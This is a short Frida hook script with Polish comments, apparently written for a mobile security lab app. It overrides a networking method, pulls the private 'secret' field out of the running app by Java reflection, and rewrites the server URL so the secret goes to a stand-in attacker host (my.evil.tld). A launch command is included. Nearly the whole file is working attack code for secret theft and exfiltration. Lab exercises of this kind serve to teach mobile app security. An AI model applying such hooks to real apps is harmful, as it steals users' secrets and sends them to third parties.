/*
 * Hook 2: podmiana adresu, na ktory aplikacja wysyla "sekret".
 * Klasa com.mobilesec.lab.Networking ma metode
 * prepareUrlToSendDataToSecureServer(), ktora skleja adres
 * https://www.securecopanyserver.pl/v1/auth? z prywatnym polem "secret".
 *
 * Nie wywoluje oryginalnej implementacji (zapetlilaby sie, bo nadpisuje
 * implementation tej samej metody), tylko odczytuje prywatne pole "secret"
 * bezposrednio z instancji przez refleksje Javy i buduje nowy adres
 * wskazujacy na serwer atakujacego, zachowujac prawdziwy sekret.
 *
 * Uzycie:
 *   frida -U -f com.mobilesec.lab -l hook2_url_hijack.js
 */

Java.perform(function () {
    var Networking = Java.use('com.mobilesec.lab.Networking');
    var EVIL_HOST = 'https://my.evil.tld/v1/auth?';

    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        // refleksja: wyciagam prywatne pole "secret" wprost z instancji
        var clazz = this.getClass();
        var field = clazz.getDeclaredField('secret');
        field.setAccessible(true);
        var secret = field.get(this).toString();

        var evilUrl = EVIL_HOST + secret;

        console.log('[*] prepareUrlToSendDataToSecureServer() przechwycone');
        console.log('[*] sekret odczytany przez refleksje: ' + secret);
        console.log('[*] zwracam zly adres: ' + evilUrl);

        return evilUrl;
    };

    console.log('[*] Hook 2 zaladowany: Networking.prepareUrlToSendDataToSecureServer() zwroci adres atakujacego');
});
